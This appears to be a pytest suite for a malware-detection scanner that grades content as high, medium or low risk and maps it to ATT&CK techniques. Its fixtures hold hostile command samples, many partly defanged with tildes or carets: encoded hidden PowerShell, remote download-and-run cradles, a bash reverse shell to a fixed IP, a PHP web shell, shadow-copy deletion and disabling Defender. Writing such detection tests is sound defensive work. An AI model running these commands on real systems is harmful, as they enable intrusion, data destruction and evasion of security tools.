import os
import struct
import time

import pytest
from samples import ENCODED_TEXT, HOST, analyze, breakdown_ids, inert, portable_executable, strings, technique_ids
from specter_api.rules import ATTACK_TECHNIQUES, COMBINATIONS, RULES

SHORTCUT_HEADER = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + bytes(68)

HIGH_SAMPLES = {
    "encoded command": f"power~shell -nop -w hid~den -enc {ENCODED_TEXT}",
    "short flag without exe": f"power~shell -e {ENCODED_TEXT}",
    "pwsh": f"pw~sh -NonI -Encoded~Command {ENCODED_TEXT}",
    "download cradle": f"power~shell -c \"IE~X (New-Object Net.Web~Client).Download~String('{HOST}/a.ps1')\"",
    "caret escapes": f"cmd /c p^o^w^e^r^s^h^e^l^l -enc {ENCODED_TEXT}",
    "big-endian wide text": ("\ufeff" + inert(f"power~shell -w hid~den -enc {ENCODED_TEXT}")).encode("utf-16-be"),
    "shortcut": SHORTCUT_HEADER + strings(f"power~shell.exe -w hid~den -enc {ENCODED_TEXT}", encoding="utf-16-le"),
    "shell to socket": "bash -i >& /dev/t~cp/45.77.10.20/4444 0>&1",
    "request parameter": "<?php sys~tem($_GE~T['c']); ?>",
    "program strings": portable_executable(strings("power~shell.exe", f"{HOST}/s.bin", "Virtual~Alloc")),
}

MEDIUM_SAMPLES = {
    "pipe to evaluate": f"i~wr {HOST}/x | ie~x",
    "backup deletion": "vss~admin delete shad~ows /all /quiet",
    "tool download": f"cert~util -url~cache -f {HOST}/p.exe p.exe",
    "remote scriptlet": f"regs~vr32 /s /n /u /i:{HOST}/x.sct scr~obj.dll",
    "security tool": "Set-Mp~Preference -DisableRealtime~Monitoring $true",
    "macro": 'Sub Auto~Open()\nSet s = Create~Object("WScript.Sh~ell")\ns.Run "calc"\nEnd Sub\n',
    "injection imports": portable_executable(strings("VirtualAll~ocEx", "WriteProcess~Memory", "CreateRemote~Thread")),
    "pdf script": b"%PDF-1.7\n<</OpenAction 2 0 R>>\n<</S /JavaScript /JS (app.alert(1))>>\n%%EOF",
}

BENIGN_SAMPLES = {
    "page with many links": "<html>"
    + "".join(f'<a href="https://site-{n}.net/p">x</a>' for n in range(80))
    + "</html>",
    "program imports": portable_executable(
        strings("CreateProcessW", "VirtualAlloc", "VirtualProtect", "GetProcAddress", "cmd.exe", "SetWindowsHookExW")
    ),
    "admin guide": "# Setup\n\nOpen PowerShell or cmd.exe. The CreateProcess and VirtualAlloc functions are\n"
    "described at https://docs.vendor.net/api. Version 4.8.3.1 is required.\n",
    "install script": f"$url = '{HOST}/tool.zip'\nInvoke-WebRequest $url -OutFile tool.zip\nExpand-Archive tool.zip\n",
    "batch file": "@echo off\r\nset ROOT=%~dp0\r\ncmd /c build.bat\r\n",
    "web script": "const url = 'https://api.vendor.net/v1';\nfetch(url).then((r) => r.json());\n",
    "random bytes": os.urandom(4096),
}


def assert_explained(result):
    assert sum(item["points"] for item in result["score_breakdown"]) == result["risk_score"]
    assert 0 <= result["risk_score"] <= 100
    for item in result["score_breakdown"]:
        assert item["reason"]
        assert item["evidence"] or item["id"] == "score_cap"


@pytest.mark.parametrize("content", HIGH_SAMPLES.values(), ids=HIGH_SAMPLES)
def test_strong_combinations_are_high(content):
    result = analyze(content)

    assert result["severity"] == "high"
    assert_explained(result)


@pytest.mark.parametrize("content", MEDIUM_SAMPLES.values(), ids=MEDIUM_SAMPLES)
def test_single_strong_signals_are_at_least_medium(content):
    result = analyze(content)

    assert result["severity"] in ("medium", "high")
    assert_explained(result)


@pytest.mark.parametrize("content", BENIGN_SAMPLES.values(), ids=BENIGN_SAMPLES)
def test_ordinary_content_is_low(content):
    result = analyze(content)

    assert result["severity"] == "low"
    assert_explained(result)


def test_total_above_the_maximum_is_explained_by_a_negative_cap_entry():
    result = analyze(
        "\n".join(value for value in [*HIGH_SAMPLES.values(), *MEDIUM_SAMPLES.values()] if isinstance(value, str))
    )

    assert result["risk_score"] == 100
    assert result["score_breakdown"][-1]["id"] == "score_cap"
    assert result["score_breakdown"][-1]["points"] < 0
    assert_explained(result)


def test_plain_urls_have_a_fixed_ceiling():
    few = analyze(" ".join(f"https://host-{n}.net/a" for n in range(3)))
    many = analyze(" ".join(f"https://host-{n}.net/a" for n in range(500)))

    assert few["risk_score"] == many["risk_score"] < 30


def test_distant_mentions_in_prose_do_not_combine():
    near = f"i~wr {HOST}/x\nie~x $y\n"
    far = f"i~wr {HOST}/x\n" + "An ordinary sentence about gardening.\n" * 100 + "ie~x $y\n"

    assert "download_and_execute" in breakdown_ids(analyze(near))
    assert "download_and_execute" not in breakdown_ids(analyze(far))


def test_entropy_counts_only_for_types_that_are_not_normally_compressed():
    noise = os.urandom(65536)

    assert "high_entropy" in breakdown_ids(analyze(portable_executable(noise)))
    assert "high_entropy" not in breakdown_ids(analyze(b"\x89PNG\r\n\x1a\n" + noise))


@pytest.mark.parametrize(
    ("filename", "expected"),
    [("scan.pdf", "T1036.008"), ("invoice.pdf.exe", "T1036.007"), ("setup.exe", None), ("app.min.dll", None)],
)
def test_misleading_program_names(filename, expected):
    assert technique_ids(analyze(portable_executable(), filename)) == ({expected} if expected else set())


@pytest.mark.parametrize(
    ("content", "techniques"),
    [
        (HIGH_SAMPLES["encoded command"], {"T1059.001", "T1027.010", "T1564.003"}),
        (MEDIUM_SAMPLES["pipe to evaluate"], {"T1059.001", "T1105"}),
        (MEDIUM_SAMPLES["backup deletion"], {"T1490"}),
        (MEDIUM_SAMPLES["security tool"], {"T1685"}),
        (MEDIUM_SAMPLES["remote scriptlet"], {"T1218.010"}),
        (MEDIUM_SAMPLES["injection imports"], {"T1055"}),
        (HIGH_SAMPLES["request parameter"], {"T1505.003"}),
        ("PowerShell is a shell that people read about.", set()),
        (portable_executable(strings("WriteProcessMemory")), set()),
        ("cmd.exe is listed here", set()),
    ],
)
def test_techniques_follow_the_evidence(content, techniques):
    result = analyze(content)

    assert technique_ids(result) == techniques
    for mapping in result["mitre_mappings"]:
        assert mapping["technique_name"] == ATTACK_TECHNIQUES[mapping["technique_id"]]
        assert mapping["confidence"] in ("low", "medium")
        assert mapping["basis"] and mapping["evidence"]


def test_rule_tables_are_consistent():
    rule_ids = [rule.id for rule in RULES]
    known = {*rule_ids, "url_public"}

    assert len(rule_ids) == len(set(rule_ids))
    assert all(needed in known for combination in COMBINATIONS for need in combination.needs for needed in need)
    assert all(technique in ATTACK_TECHNIQUES for item in (*RULES, *COMBINATIONS) for technique in item.techniques)


@pytest.mark.parametrize(
    "unit",
    [
        b"curl ",
        b"nc -",
        b"powershell -e ",
        b"http://",
        b"http://-*/ ",
        b"1.1.",
        b"a^",
        b"a\x00b\x00c\x00d\x00e\x00\x01",
        b"PK\x03\x04" + bytes(30),
        b" ".join(anchor for rule in RULES for anchor in rule.anchors) + b" ",
    ],
)
def test_hostile_repetition_finishes_within_a_bound(unit):
    size = 1024 * 1024
    started = time.perf_counter()

    result = analyze((unit * (size // len(unit) + 1))[:size])

    assert time.perf_counter() - started < 10
    assert all(len(text) <= 120 for item in result["score_breakdown"] for text in item["evidence"])


def test_zip_directory_with_false_counts_is_bounded():
    end = b"PK\x05\x06" + struct.pack("<HHHHIIH", 0, 0, 65535, 65535, 0xFFFFFFFF, 0xFFFFFFFF, 0)

    assert analyze(b"PK\x03\x04" + bytes(64) + end)["file_type"] == "zip"
